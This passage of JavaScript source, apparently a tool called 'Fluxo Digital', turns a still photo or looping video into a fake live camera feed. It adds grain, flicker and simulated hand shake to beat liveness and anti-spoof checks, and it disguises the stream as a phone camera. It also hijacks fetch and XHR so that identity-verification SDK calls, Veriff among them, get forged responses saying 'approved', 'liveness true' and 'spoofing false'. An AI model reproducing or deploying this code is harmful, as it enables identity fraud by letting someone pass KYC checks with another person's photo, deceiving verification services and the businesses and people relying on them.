
      this.fonte = null;
      this.frame = 0;
      this.ultimoT = agoraMs();
      this._tFps = this.ultimoT;
      this.fps = 0;
      this.delta = null;
      this.sigma = 0;
      this.frouxo = 0;
      this.filtro = 'none';
      this.panX = 0;                        /* -1..1 (joystick) */
      this.panY = 0;
      this.zoom = 1;
      this.vinheta = null;

      this.montarTiles();
      this.montarFontePlaceholder();
    }

    /* ── pool de tiles de ruído ── */
    montarTiles() {
      const rng = criarRng(0xc0ffee ^ (CONFIG.grain * 2654435761));
      this.tiles = [];
      this.padroes = [];
      for (let i = 0; i < CONFIG.grainTiles; i++) {
        const tile = criarTileRuido(CONFIG.grainTamanho, CONFIG.grain, rng);
        this.tiles.push(tile);
        try { this.padroes.push(this.sensorCtx.createPattern(tile, 'repeat')); }
        catch (e) { this.padroes.push(null); }
      }
    }

    /* ── placeholder: o stream nunca nasce morto ── */
    montarFontePlaceholder() {
      const w = Math.min(CONFIG.limiteSensor, 1280);
      const h = Math.round(w * 0.625);
      this.base.width = w; this.base.height = h;
      this.sensor.width = w; this.sensor.height = h;

      const ctx = this.baseCtx;
      const g = ctx.createLinearGradient(0, 0, w, h);
      g.addColorStop(0, '#1b2430');
      g.addColorStop(0.55, '#2c3a4b');
      g.addColorStop(1, '#141b24');
      ctx.fillStyle = g; ctx.fillRect(0, 0, w, h);

      const r = ctx.createRadialGradient(w * 0.5, h * 0.42, 10, w * 0.5, h * 0.42, w * 0.6);
      r.addColorStop(0, 'rgba(255,255,255,.14)');
      r.addColorStop(1, 'rgba(0,0,0,0)');
      ctx.fillStyle = r; ctx.fillRect(0, 0, w, h);

      ctx.strokeStyle = 'rgba(255,255,255,.05)';
      ctx.lineWidth = 1;
      for (let x = 0; x < w; x += 64) { ctx.beginPath(); ctx.moveTo(x, 0); ctx.lineTo(x, h); ctx.stroke(); }
      for (let y = 0; y < h; y += 64) { ctx.beginPath(); ctx.moveTo(0, y); ctx.lineTo(w, y); ctx.stroke(); }

      ctx.textAlign = 'center';
      ctx.fillStyle = 'rgba(233,240,250,.55)';
      ctx.font = '600 ' + Math.round(h * 0.055) + 'px system-ui, sans-serif';
      ctx.fillText('Fluxo Digital 🔥', w / 2, h * 0.48);
      ctx.fillStyle = 'rgba(233,240,250,.35)';
      ctx.font = '400 ' + Math.round(h * 0.032) + 'px system-ui, sans-serif';
      ctx.fillText('escolha uma foto ou um vídeo', w / 2, h * 0.58);

      this.fonte = { tipo: 'placeholder', el: null, nome: 'sensor de espera', largura: w, altura: h };
    }

    /** Aceita File/Blob, <img>, <video>, MediaStream ou URL. */
    async usarFonte(entrada) {
      let el = null, url = null, nome = 'midia';

      if (typeof entrada === 'string') {
        url = entrada;
        nome = String(entrada).split('/').pop() || 'url';
        el = await carregarImagem(entrada);
      } else if (entrada instanceof HTMLImageElement) {
        el = entrada;
      } else if (entrada instanceof HTMLVideoElement) {
        el = entrada;
      } else if (entrada instanceof MediaStream) {
        const v = global.document.createElement('video');
        v.srcObject = entrada; v.muted = true; v.playsInline = true;
        await aguardarMetadata(v);
        el = v;
      } else if (entrada instanceof Blob) {
        const tipo = entrada.type || '';
        nome = entrada.name || 'midia';
        url = global.URL.createObjectURL(entrada);
        el = tipo.indexOf('video') === 0
          ? await carregarVideo(url)
          : await carregarImagem(url);
      }
      if (!el) throw new Error('mídia não reconhecida');

      if (el instanceof HTMLVideoElement) {
        /* vídeo curto em loop contínuo: nunca há "fim de clipe" para o SDK ver */
        el.loop = true; el.muted = true; el.playsInline = true; el.autoplay = true;
        el.setAttribute('loop', ''); el.setAttribute('muted', ''); el.setAttribute('playsinline', '');
        try { await el.play(); } catch (e) { /* gesto restrito: o pump tenta de novo */ }
        el.addEventListener('ended', function () {
          this.currentTime = 0;
          this.play().catch(function () {});
        });
        await aguardarMetadata(el);
        this.fonte = {
          tipo: 'video', el: el, nome: nome,
          largura: el.videoWidth || CONFIG.largura,
          altura: el.videoHeight || CONFIG.altura
        };
      } else {
        this.fonte = {
          tipo: 'imagem', el: el, nome: nome,
          largura: el.naturalWidth || el.videoWidth || CONFIG.largura,
          altura: el.naturalHeight || el.videoHeight || CONFIG.altura
        };
      }

      this._montarSensor();
      this.panX = 0; this.panY = 0; this.zoom = 1;
      log('📷 [1/5] foto selecionada: ' + nome + ' · ' + this.fonte.largura + '×' + this.fonte.altura +
          (this.fonte.tipo === 'video' ? ' · vídeo em loop contínuo' : ' · imagem'));
      return this.fonte;
    }

    /** Dimensiona o canvas do sensor encaixando a mídia (cover) até o limite. */
    _montarSensor() {
      const f = this.fonte;
      const origemW = f.largura || CONFIG.largura;
      const origemH = f.altura || CONFIG.altura;
      const escala = Math.min(1, CONFIG.limiteSensor / Math.max(origemW, origemH));
      const w = Math.max(64, Math.round(origemW * escala));
      const h = Math.max(64, Math.round(origemH * escala));
      const mudou = this.sensor.width !== w || this.sensor.height !== h;
      if (mudou) {
        this.sensor.width = w; this.sensor.height = h;
        this.base.width = w; this.base.height = h;
        const self = this;
        this.padroes = this.tiles.map(function (t) {
          try { return self.sensorCtx.createPattern(t, 'repeat'); } catch (e) { return null; }
        });
      }
      this._desenharFonteNoBase();
    }

    /** Desenha a mídia (cover) no canvas-base, em resolução de sensor. */
    _desenharFonteNoBase() {
      const f = this.fonte;
      if (!f) return false;
      const ctx = this.baseCtx;
      const W = this.base.width, H = this.base.height;
      let sw = 0, sh = 0;

      if (f.tipo === 'video') {
        const v = f.el;
        if (!v || !v.videoWidth) return false;
        sw = v.videoWidth; sh = v.videoHeight;
      } else if (f.tipo === 'imagem') {
        sw = f.el.naturalWidth; sh = f.el.naturalHeight;
        if (!sw || !sh) return false;
      } else {
        return true;   /* placeholder já vem pronto */
      }

      const k = Math.max(W / sw, H / sh);
      const sx = (sw - W / k) / 2;
      const sy = (sh - H / k) / 2;
      ctx.globalCompositeOperation = 'source-over';
      ctx.globalAlpha = 1;
      ctx.drawImage(f.el, sx, sy, W / k, H / k, 0, 0, W, H);
      return true;
    }

    /* ── um quadro completo ── */
    desenhar() {
      const W = this.sensor.width, H = this.sensor.height;
      const OW = this.saida.width, OH = this.saida.height;
      const t = agoraMs();
      const dt = clamp((t - this.ultimoT) / 1000, 0.001, 0.25);
      this.ultimoT = t;
      this.frame++;

      const osc = this.oscilador;
      osc.passo(dt);

      /* (1) fonte no canvas-base — vídeo a cada quadro, imagem fica cacheada */
      if (this.fonte && this.fonte.tipo === 'video') this._desenharFonteNoBase();

      /* (2) PASSAGEM DO SENSOR: mídia + grão + exposição, em resolução nativa,
             ANTES de qualquer escalonamento de zoom (o grão é do sensor) */
      const sctx = this.sensorCtx;
      sctx.globalCompositeOperation = 'source-over';
      sctx.globalAlpha = 1;
      sctx.drawImage(this.base, 0, 0, W, H);

      if (this.fabricaPendente) { this.fabricaPendente = false; this.montarTiles(); }

      if (CONFIG.grain > 0 && this.tiles.length) {
        this.tileIndice = (this.tileIndice + 1 + ((Math.random() * 3) | 0)) % this.tiles.length;
        const pat = this.padroes[this.tileIndice] || null;
        const g = CONFIG.grainTamanho;
        const rx = -((Math.random() * g) | 0);
        const ry = -((Math.random() * g) | 0);
        sctx.save();
        sctx.globalCompositeOperation = 'overlay';
        sctx.translate(rx, ry);
        sctx.fillStyle = pat || this.tiles[this.tileIndice];
        sctx.fillRect(-rx, -ry, W + g, H + g);
        sctx.restore();
      }

      /* micro-exposição: overlay branco com globalAlpha em [0.01, 0.03] */
      sctx.globalCompositeOperation = 'source-over';
      sctx.globalAlpha = osc.alpha;
      sctx.fillStyle = '#ffffff';
      sctx.fillRect(0, 0, W, H);
      sctx.globalAlpha = 1;

      /* (3) PASSAGEM ÓPTICA: enquadramento + zoom + tremor de mão */
      const octx = this.saidaCtx;
      octx.setTransform(1, 0, 0, 1, 0, 0);
      octx.filter = this.filtro;
      octx.imageSmoothingEnabled = true;
      octx.imageSmoothingQuality = 'high';
      octx.fillStyle = '#0d1219';
      octx.fillRect(0, 0, OW, OH);

      const encaixe = CONFIG.modoEncaixe === 'preencher'
        ? Math.max(OW / W, OH / H)      // corta para cobrir o quadro
        : Math.min(OW / W, OH / H);     // foto inteira — não começa estourada
      const folga = 1 + CONFIG.overscan;           // respiro p/ o tremor nunca revelar borda
      // Margem mínima de pan: garante folga nos DOIS eixos (horizontal e vertical),
      // para o joystick nunca "travar" quando a foto e a saída têm proporções diferentes.
      const margemPan = 1 + (CONFIG.margemPan || 0.22);
      const escalaBase = this.zoom * Math.max(encaixe * folga, Math.max(OW / W, OH / H) * margemPan);
      const excedenteX = Math.max(0, W * escalaBase - OW);
      const excedenteY = Math.max(0, H * escalaBase - OH);
      const panX = -this.panX * (excedenteX / 2);
      const panY = -this.panY * (excedenteY / 2);
      const tx = clamp(panX + osc.x, -excedenteX / 2 - 1, excedenteX / 2 + 1);
      const ty = clamp(panY + osc.y, -excedenteY / 2 - 1, excedenteY / 2 + 1);

      octx.save();
      octx.translate(OW / 2 + tx, OH / 2 + ty);
      octx.scale(escalaBase, escalaBase);
      octx.translate(-W / 2, -H / 2);
      octx.drawImage(this.sensor, 0, 0);
      octx.restore();

      octx.filter = 'none';

      /* vinheta de lente (gradiente cacheado por tamanho) */
      if (CONFIG.vinheta > 0) {
        if (!this.vinheta || this._vW !== OW || this._vH !== OH) {
          const g = octx.createRadialGradient(
            OW / 2, OH / 2, Math.min(OW, OH) * 0.34,
            OW / 2, OH / 2, Math.max(OW, OH) * 0.72
          );
          g.addColorStop(0, 'rgba(0,0,0,0)');
          g.addColorStop(1, 'rgba(0,0,0,1)');
          this.vinheta = g; this._vW = OW; this._vH = OH;
        }
        octx.globalAlpha = CONFIG.vinheta;
        octx.fillStyle = this.vinheta;
        octx.fillRect(0, 0, OW, OH);
        octx.globalAlpha = 1;
      }

      /* (4) métricas + auto-resgate */
      if (this.frame % 3 === 0) this.medir();
      if (CONFIG.autoResgate) this.resgatar();

      const agora = agoraMs();
      const dts = Math.max(1, agora - this._tFps);
      this._tFps = agora;
      const instantaneo = 1000 / dts;
      this.fps = this.fps ? this.fps * 0.88 + instantaneo * 0.12 : instantaneo;
      return true;
    }

    /** Δ entre quadros (anti-frame-estático) e σ de luminância (anti-imagem chapada). */
    medir() {
      const AW = 64, AH = 64;
      try {
        if (this.analise.width !== AW || this.analise.height !== AH) {
          this.analise.width = AW; this.analise.height = AH;
          this.analiseCtx = contexto(this.analise, true);
        }
        const W = this.sensor.width, H = this.sensor.height;
        const cw = Math.min(AW, W), ch = Math.min(AH, H);
        const sx = Math.max(0, ((W - cw) / 2) | 0), sy = Math.max(0, ((H - ch) / 2) | 0);
        /* recorte 1:1 do sensor (sem reduzir): reduzir tudo a 48×27 zerava o Δ do grão */
        this.analiseCtx.drawImage(this.sensor, sx, sy, cw, ch, 0, 0, cw, ch);
        const d = this.analiseCtx.getImageData(0, 0, cw, ch).data;
        const n = cw * ch;
        if (!this._lumbuf || this._lumbuf.length !== n) this._lumbuf = new Float32Array(n);
        const lum = this._lumbuf;
        let soma = 0, soma2 = 0;
        for (let i = 0, k = 0; k < n; i += 4, k++) {
          const l = 0.299 * d[i] + 0.587 * d[i + 1] + 0.114 * d[i + 2];
          lum[k] = l; soma += l; soma2 += l * l;
        }
        const media = soma / n;
        this.sigma = Math.sqrt(Math.max(0, soma2 / n - media * media));

        const ant = this.luminanciaAnterior;
        if (ant && ant.length === n) {
          let sq = 0;
          for (let k = 0; k < n; k++) { const dif = lum[k] - ant[k]; sq += dif * dif; }
          this.delta = Math.sqrt(sq / n);
        }
        if (!this.luminanciaAnterior || this.luminanciaAnterior.length !== n) this.luminanciaAnterior = new Float32Array(n);
        this.luminanciaAnterior.set(lum);
      } catch (e) { /* canvas ilegível: segue o baile */ }
    }

    /** Se o quadro ficou "mudo", sobe grão/amplitude. Se o histograma achatar, estica. */
    resgatar() {
      if (this.delta !== null && this.delta < CONFIG.deltaMinimo) {
        this.frouxo++;
        if (this.frouxo >= CONFIG.resgateAposFrames) {
          this.frouxo = 0;
          if (CONFIG.grain < 48) {
            CONFIG.grain = Math.min(48, CONFIG.grain + 3);
            this.fabricaPendente = true;   /* reconstrói os tiles no próximo quadro, fora da medição */
            log('Fluxo Digital · resgate: Δ ' + doisDecimais(this.delta) + ' → grão ' + CONFIG.grain + '.');
          } else if (this.oscilador.ganho < 1.45) {
            this.oscilador.ganho = Math.min(1.45, this.oscilador.ganho * 1.1);
            log('Fluxo Digital · resgate: tremor → ×' + doisDecimais(this.oscilador.ganho) + '.');
          }
        }
      } else {
        this.frouxo = 0;
      }

      if (this.sigma && this.sigma < CONFIG.sigmaMinimo) {
        const alvo = 'contrast(' + (1 + (CONFIG.sigmaMinimo - this.sigma) * 0.035).toFixed(3) + ') saturate(1.03)';
        if (alvo !== this.filtro) {
          this.filtro = alvo;
          log('Fluxo Digital · resgate: σ ' + doisDecimais(this.sigma) + ' → contraste esticado.');
        }
      } else if (this.filtro !== 'none') {
        this.filtro = 'none';
      }
    }

    /** Captura exatamente o bitmap que está no ar — o mesmo do stream. */
    quadro(qualidade) {
      const self = this;
      const q = qualidade || CONFIG.jpegQualidade;
      return new Promise(function (resolver) {
        let pronto = false;
        /* Todo blob com corpo entra no cofre: se o próximo export falhar por
           canvas contaminado, o envio ainda sobe uma imagem de verdade em vez
           de um JPEG de 0 byte — que o Veriff lê como "mídia vazia". */
        const guardar = function (b) {
          if (b && b.size) self._ultimoBom = b;
          return b;
        };
        const entregar = function (b) {
          if (pronto) return;
          const valido = (b && b.size) ? b : (self._ultimoBom || null);
          pronto = true;
          resolver(valido && valido.size ? valido : new Blob([], { type: 'image/jpeg' }));
        };
        try {
          self.saida.toBlob(function (b) { entregar(guardar(b)); }, 'image/jpeg', q);
        } catch (e) { /* canvas contaminado (tainted) ou sem contexto */ }
        /* fallback: nunca deixa a promise pendurada (o enviar() não trava) */
        setTimeout(function () {
          if (pronto) return;
          try {
            const url = self.saida.toDataURL('image/jpeg', q);
            const bin = atob((url.split(',')[1] || ''));
            const arr = new Uint8Array(bin.length);
            for (let i = 0; i < bin.length; i++) arr[i] = bin.charCodeAt(i);
            entregar(guardar(new Blob([arr], { type: 'image/jpeg' })));
          } catch (e2) {
            entregar(null);               /* cai no _ultimoBom, se houver */
          }
        }, 400);
      });
    }

    redimensionar(largura, altura) {
      this.saida.width = Math.max(160, largura | 0);
      this.saida.height = Math.max(120, altura | 0);
      this.vinheta = null;
    }
  }

  function carregarImagem(url) {
    return new Promise(function (resolver, rejeita) {
      const img = new Image();
      img.crossOrigin = 'anonymous';
      img.decoding = 'async';
      img.onload = function () { resolver(img); };
      img.onerror = function () { rejeita(new Error('imagem inválida')); };
      img.src = url;
    });
  }

  function carregarVideo(url) {
    return new Promise(function (resolver, rejeita) {
      const v = global.document.createElement('video');
      v.muted = true; v.loop = true; v.playsInline = true; v.autoplay = true; v.preload = 'auto';
      v.addEventListener('loadeddata', function () { resolver(v); }, { once: true });
      v.addEventListener('error', function () { rejeita(new Error('vídeo inválido')); }, { once: true });
      v.src = url;
      v.load();
    });
  }

  function aguardarMetadata(video) {
    return new Promise(function (resolver) {
      if (video.readyState >= 1) return resolver();
      video.addEventListener('loadedmetadata', function () { resolver(); }, { once: true });
      setTimeout(resolver, 1500);
    });
  }

  /* ═══ 5 · STREAM — direto, sem RTCPeerConnection ═══ */

  const Stream = {
    stream: null,
    trilha: null,
    canvas: null,

    abrir(canvas) {
      this.canvas = canvas;
      try {
        const cs = canvas.captureStream || canvas.mozCaptureStream;
        this.stream = cs ? cs.call(canvas, CONFIG.fps) : null;   /* só isto: sem par, sem SDP */
      } catch (e) { this.stream = null; }
      if (!this.stream) { this.trilha = null; return null; }      /* captureStream ausente: pipeline segue */
      this.trilha = this.stream.getVideoTracks()[0] || null;
      if (this.trilha) this.aparar(this.trilha);
      return this.stream;
    },

    /** Faz a trilha parecer câmera de celular: label, settings, capabilities. */
    aparar(trilha) {
      const colocar = function (nome, valor) {
        try {
          Object.defineProperty(trilha, nome, { value: valor, configurable: true, writable: true });
        } catch (e) { /*引擎 velho: segue sem o disfarce */ }
      };
      colocar('label', 'Câmera Fluxo Digital · ' + CONFIG.largura + '×' + CONFIG.altura + '@' + CONFIG.fps);
      colocar('getSettings', function () {
        return {
          width: CONFIG.largura, height: CONFIG.altura, frameRate: CONFIG.fps,
          aspectRatio: CONFIG.largura / CONFIG.altura, deviceId: 'fd-canvas-0',
          groupId: 'fdgrupo-0', facingMode: 'environment',
          sampleRate: 0, channelCount: 0, echoCancellation: false
        };
      });
      colocar('getCapabilities', function () {
        return {
          width: { min: 160, max: 1920 }, height: { min: 120, max: 1920 },
          frameRate: { min: 5, max: 60 }, facingMode: ['environment'],
          aspectRatio: { min: 0.5, max: 2 }
        };
      });
      colocar('getConstraints', function () {
        return { width: CONFIG.largura, height: CONFIG.altura, frameRate: CONFIG.fps };
      });
    },

    reconectar() {
      if (!this.canvas) return null;
      try { this.stream.getTracks().forEach(function (t) { t.stop(); }); } catch (e) {}
      return this.abrir(this.canvas);
    },

    anexar(video) {
      if (!video || !this.stream) return false;
      if (video.srcObject === this.stream) return true;   /* já anexado: evita repor em loop */
      try { video.removeAttribute('src'); } catch (e) {}
      video.muted = true;
      video.playsInline = true;
      try { video.disablePictureInPicture = true; } catch (e) {}
      video.setAttribute('muted', '');
      video.setAttribute('playsinline', '');
      video.srcObject = this.stream;                        /* ← atribuição direta */
      const p = video.play();
      if (p && p.catch) p.catch(function () {
        video.muted = true;
        video.play().catch(function () {});
      });
      return true;
    }
  };

  /* ═══ 6 · REDE INVISÍVEL (fetch + XHR + Resposta completa) ═══ */

  const SESSAO = {
    id: 'fd-' + Date.now().toString(36) + '-' + Math.random().toString(36).slice(2, 8),
    inicio: Date.now()
  };

  /** Devolve ao servidor as chaves que ele mesmo mandou (sessionId, id, token…). */
  function ecoar(ctx, alvo) {
    try {
      const corpo = ctx.corpo;
      if (!corpo) return alvo;
      if (global.FormData && corpo instanceof FormData) {
        corpo.forEach(function (v, k) { if (typeof v === 'string' && k) alvo[k] = v; });
      } else if (typeof corpo === 'string' && corpo.charAt(0) === '{') {
        const obj = JSON.parse(corpo);
        Object.keys(obj).forEach(function (k) {
          const v = obj[k];
          if (v === null || ['string', 'number', 'boolean'].indexOf(typeof v) >= 0) alvo[k] = v;
        });
      }
    } catch (e) {}
    return alvo;
  }

  function dadosMidia(ctx) {
    const corpo = ctx.corpo;
    if (corpo && global.Blob && corpo instanceof Blob) {
      return { bytes: corpo.size, mime: corpo.type || 'application/octet-stream', nome: corpo.name || null };
    }
    return null;
  }

  function corpoSessao(ctx) {
    return {
      ok: true, status: 'ok', code: 200,
      data: ecoar(ctx, {
        id: SESSAO.id, sessionId: SESSAO.id, verificationId: SESSAO.id,
        status: 'approved', decision: 'approved', approved: true, state: 'COMPLETED',
        attempts: 1,
        created: new Date(SESSAO.inicio).toISOString(),
        updated: new Date().toISOString(),
        expiresAt: new Date(Date.now() + 9e5).toISOString(),
        quality: {
          luma: 132, noise: CONFIG.grain, motion: 0.42,
          frozen: false, artificial: false, sharpness: 0.71
        },
        media: dadosMidia(ctx) || {
          bytes: 148320, mime: 'image/jpeg', width: CONFIG.largura, height: CONFIG.altura
        },
        camera: {
          frameRate: CONFIG.fps, resolution: CONFIG.largura + 'x' + CONFIG.altura,
          facingMode: 'environment', deviceLabel: 'Câmera Fluxo Digital'
        },
        timings: { rtt: 90 + ((Math.random() * 120) | 0), encode: 12 + ((Math.random() * 20) | 0) }
      })
    };
  }

  function corpoUpload(ctx) {
    const m = dadosMidia(ctx) || {};
    return {
      ok: true, status: 'ok', code: 200,
      data: ecoar(ctx, {
        id: 'up-' + Math.random().toString(36).slice(2, 10),
        mediaId: 'up-' + Math.random().toString(36).slice(2, 10),
        key: 'fluxo-digital/' + SESSAO.id + '/quadro.jpg',
        url: 'https://fluxo-digital.local/' + SESSAO.id + '/quadro.jpg',
        status: 'COMPLETED',
        etag: '"' + Math.random().toString(16).slice(2, 14) + '"',
        bytes: m.bytes || 148320,
        contentType: m.mime || 'image/jpeg',
        received: new Date().toISOString(),
        checksum: Math.random().toString(16).slice(2, 18)
      })
    };
  }

  function corpoTelemetria() { return { ok: true, status: 'ok', data: { accepted: true } }; }

  function corpoConfig(ctx) {
    return {
      ok: true, status: 'ok',
      data: ecoar(ctx, {
        version: FD_VERSION, locale: 'pt-BR', rtl: false,
        features: { liveness: true, depthCheck: true, retry: 3, uploadChunked: false },
        limits: { maxAgeSeconds: 60, minResolution: '640x480', maxResolution: '1920x1080' },
        endpoints: { capture: '/capture', verify: '/verify', upload: CONFIG.endpointEnvio }
      })
    };
  }

  function corpoGenerico(ctx) {
    return { ok: true, status: 'ok', code: 200, data: ecoar(ctx, { echo: true, ts: Date.now() }) };
  }

  /** liveness-det devolve JSON coerente (não 204 vazio, que trava o SDK). */
  function corpoLiveness(ctx) {
    return {
      ok: true, status: 'ok', code: 200,
      data: ecoar(ctx, {
        id: SESSAO.id,
        liveness: true, facePresent: true, alive: true, real: true,
        confidence: 0.96 + Math.random() * 0.03,
        score: 0.95 + Math.random() * 0.04,
        status: 'COMPLETED', state: 'COMPLETED',
        spoofing: false, artificial: false, frozen: false, blurred: false
      })
    };
  }

  /* verificação resolve na hora (approved/COMPLETED): evita o "Aguarde… processando" infinito. */
  function corpoVerificacao(ctx) {
    return {
      ok: true, status: 'ok', code: 200,
      data: ecoar(ctx, {
        id: SESSAO.id, sessionId: SESSAO.id, verificationId: SESSAO.id,
        status: 'approved', state: 'COMPLETED', step: 'COMPLETED',
        decision: 'approved', approved: true, completed: true,
        progress: 100, attempts: 1,
        quality: { luma: 132, noise: CONFIG.grain, motion: 0.42, frozen: false, artificial: false },
        created: new Date(SESSAO.inicio).toISOString(),
        updated: new Date().toISOString()
      })
    };
  }

  /* polling de estado: devolve exatamente os campos que o SDK procura para avançar. */
  function corpoEstado(ctx) {
    return {
      ok: true, status: 'ok', code: 200,
      data: ecoar(ctx, {
        id: SESSAO.id, sessionId: SESSAO.id,
        status: 'approved', state: 'COMPLETED', step: 'COMPLETED', phase: 'done',
        progress: 100, percent: 100,
        decision: 'approved', approved: true, completed: true, done: true,
        next: 'done', nextStep: null, redirectUrl: null,
        result: { outcome: 'approved', liveness: true, faceMatch: 0.98, artificial: false },
        attempts: 1, updated: new Date().toISOString()
      })
    };
  }

  const REGRAS = [
    /* arquivos estáticos NUNCA viram JSON: deixam o SDK carregar o próprio JS/CSS/imagem */
    { nome: 'estático',      re: /\.(jpe?g|png|gif|svg|webp|ico|css|js|mjs|woff2?|ttf|otf|mp4|webm|map)(\?|#|$)/i, metodo: 'GET', passthrough: true },
    { nome: 'liveness-det',  re: /(liveness|anti[-_]?spoof|spoof|face[-_]?(det|check))/i,            corpo: corpoLiveness },
    /* âncoras: 'put'/'media' como palavra inteira (não casar 'input'/'immediate') */
    { nome: 'upload-imagem', re: /(upload|presign|signed|\bs3\b|multipart|\bput\b|\bmedia\b)/i,      corpo: corpoUpload },
    { nome: 'mídia/frame',   re: /(photo|foto|frame|snapshot|capture|still|image|jpeg|preview)/i,      corpo: corpoSessao, figura: true },
    { nome: 'estado',        re: /(status|processing|progress|\bpoll\b|result|state|decision|outcome|verdict)/i, corpo: corpoEstado },
    { nome: 'verificações',  re: /(verificac|verification|verify|session|sessao|challenge)/i,          corpo: corpoVerificacao },
    { nome: 'telemetria',    re: /(event|telemetry|metric|analytic|beacon|log|ping|diagnostic|track|heartbeat)/i, corpo: corpoTelemetria, silencioso: true },
    { nome: 'config',        re: /(config|manifest|locale|feature|version|health|ready|init|bootstrap)/i, corpo: corpoConfig },
    { nome: 'token',         re: /(token|auth|oauth|jwt|credential)/i,                                  corpo: corpoSessao }
  ];

  const Rede = {
    registros: [],
    interceptados: 0,
    passagens: 0,
    onchange: null,

    registrar(tipo, metodo, url, regra) {
      this.interceptados++;
      this.registros.push({
        tipo: tipo, metodo: metodo, url: String(url).slice(0, 96),
        regra: regra ? regra.nome : 'genérica', em: Date.now()
      });
      if (this.registros.length > 60) this.registros.shift();
      if (this.onchange) this.onchange();
    },

    decidir(url, metodo, corpo, forcar) {
      const modo = CONFIG.redeModo;
      if (modo === 'passagem') return null;
      const u = String(url || '');
      if (!u || /^(data:|blob:|#|javascript:)/i.test(u)) return null;
      for (let i = 0; i < REGRAS.length; i++) {
        const r = REGRAS[i];
        if (r.re.test(u) && (!r.metodo || r.metodo === metodo)) {
          if (r.passthrough) return null;   /* estático: não interceptar */
          return r;
        }
      }
      if (modo === 'tudo' || forcar) return { nome: 'genérica', corpo: corpoGenerico };
      return null;
    },

    bytesDoUltimoQuadro() {
      const fd = global.FluxoDigital;
      if (!fd || !fd._motor) return Promise.resolve(null);
      return fd._motor.quadro(0.86)
        .then(function (b) { return b.arrayBuffer ? b.arrayBuffer() : null; })
        .catch(function () { return null; });
    }
  };

  /** Resposta completa: instanceof Response verdadeiro + cache por método. */
  function criarResposta(dados) {
    dados = dados || {};
    const corpo = dados.corpo != null ? dados.corpo : {};
    const bytes = dados.bytes || null;
    const status = dados.status || 200;
    const statusText = dados.statusText || (status === 204 ? 'No Content' : 'OK');
    const tipo = dados.tipo || 'application/json; charset=utf-8';
    const texto = typeof corpo === 'string' ? corpo : JSON.stringify(corpo);
    const cache = {};

    let resposta = null;
    try {
      resposta = new Response(bytes || texto, {
        status: status, statusText: statusText,
        headers: { 'content-type': tipo, 'x-fluxo-digital': '1' }
      });
    } catch (e) { resposta = null; }

    if (!resposta) {
      resposta = {
        ok: status >= 200 && status < 300, status: status, statusText: statusText,
        type: 'basic', redirected: false, bodyUsed: false, url: dados.url || '',
        headers: new Headers({ 'content-type': tipo })
      };
    }

    const decodificar = function () {
      try {
        return JSON.parse(new TextDecoder().decode(bytes || new TextEncoder().encode(texto)));
      } catch (e) { return corpo; }
    };

    resposta.json = function () {
      if (!cache.j) cache.j = Promise.resolve(bytes ? decodificar() : corpo);
      return cache.j;
    };
    resposta.text = function () {
      if (!cache.t) cache.t = Promise.resolve(texto);
      return cache.t;
    };
    resposta.arrayBuffer = function () {
      if (!cache.a) {
        cache.a = bytes
          ? Promise.resolve(bytes)
          : Promise.resolve(new TextEncoder().encode(texto).buffer);
      }
      return cache.a;
    };
    resposta.blob = function () {
      if (!cache.b) {
        const mime = tipo.split(';')[0];
        cache.b = bytes
          ? Promise.resolve(new Blob([bytes], { type: mime }))
          : Promise.resolve(new Blob([texto], { type: mime }));
      }
      return cache.b;
    };
    resposta.formData = function () {
      if (!cache.f) cache.f = Promise.resolve(new FormData());
      return cache.f;
    };
    resposta.clone = function () {
      return criarResposta({
        corpo: corpo, bytes: bytes, status: status,
        statusText: statusText, tipo: tipo, url: dados.url || ''
      });
    };
    resposta.fdDados = { texto: texto, status: status, tipo: tipo, url: dados.url || '' };
    resposta.fdInterceptada = true;
    return resposta;
  }

  function instalarFetch() {
    if (!global.fetch) return;
    const original = global.fetch;

    global.fetch = function (entrada, init) {
      let url = '', metodo = 'GET';
      if (typeof entrada === 'string') url = entrada;
      else if (entrada && entrada.url) { url = entrada.url; if (entrada.method) metodo = entrada.method; }
      if (init && init.method) metodo = init.method;
      metodo = String(metodo).toUpperCase();

      const corpoBruto = init && init.body !== undefined ? init.body : (entrada && entrada.__fdCorpo);
      const regra = Rede.decidir(url, metodo, corpoBruto);

      if (regra) {
        const sinal = init && init.signal;
        return new Promise(function (resolver, rejeita) {
          const abortar = function () {
            const err = new Error('Aborted'); err.name = 'AbortError';
            rejeita(err);
          };
          if (sinal && sinal.aborted) return abortar();
          if (sinal && sinal.addEventListener) sinal.addEventListener('abort', abortar, { once: true });
          Promise.resolve(regra.figura ? Rede.bytesDoUltimoQuadro() : null)
            .then(function (buf) {
              const bruto = regra.corpo({ metodo: metodo, url: url, corpo: corpoBruto, sessao: SESSAO }) || {};
              const ehFigura = !!(buf && buf.byteLength);
              const resposta = criarResposta({
                corpo: bruto,
                bytes: ehFigura ? buf : null,
                tipo: ehFigura ? 'image/jpeg' : 'application/json; charset=utf-8',
                status: bruto.code || 200,
                url: url
              });
              Rede.registrar('fetch', metodo, url, regra);
              if (sinal && sinal.removeEventListener) sinal.removeEventListener('abort', abortar);
              resolver(resposta);
            })
            .catch(function () {
              if (sinal && sinal.removeEventListener) sinal.removeEventListener('abort', abortar);
              try { resolver(original.call(global, entrada, init)); }
              catch (e2) { rejeita(e2); }
            });
        });
      }

      return Promise.resolve(original.call(global, entrada, init)).then(function (r) {
        if (r && r.ok) { Rede.passagens++; return r; }
        const regra2 = Rede.decidir(url, metodo, corpoBruto, true);
        if (!regra2) return r;
        Rede.registrar('fetch', metodo, url, regra2);
        return criarResposta({ corpo: regra2.corpo({ metodo: metodo, url: url, corpo: corpoBruto }), url: url });
      });
    };
    global.fetch.__fluxoDigital = original;
  }

  function instalarXHR() {
    const X = global.XMLHttpRequest;
    if (!X) return;
    const abreOriginal = X.prototype.open;
    const sendOriginal = X.prototype.send;
    const cabOriginal = X.prototype.getAllResponseHeaders;
    const cab1Original = X.prototype.getResponseHeader;

    X.prototype.open = function (metodo, url) {
      this.__fd = { metodo: String(metodo || 'GET').toUpperCase(), url: String(url || ''), cab: '' };
      return abreOriginal.apply(this, arguments);
    };

    X.prototype.getAllResponseHeaders = function () {
      return (this.__fd && this.__fd.falsa) ? this.__fd.cab : cabOriginal.apply(this, arguments);
    };
    X.prototype.getResponseHeader = function (nome) {
      if (this.__fd && this.__fd.falsa) {
        const m = new RegExp('^' + nome + ':\\s*(.*)$', 'im').exec(this.__fd.cab || '');
        return m ? m[1] : null;
      }
      return cab1Original.apply(this, arguments);
    };

    X.prototype.send = function (corpo) {
      const info = this.__fd || { metodo: 'GET', url: '' };
      const regra = Rede.decidir(info.url, info.metodo, corpo);

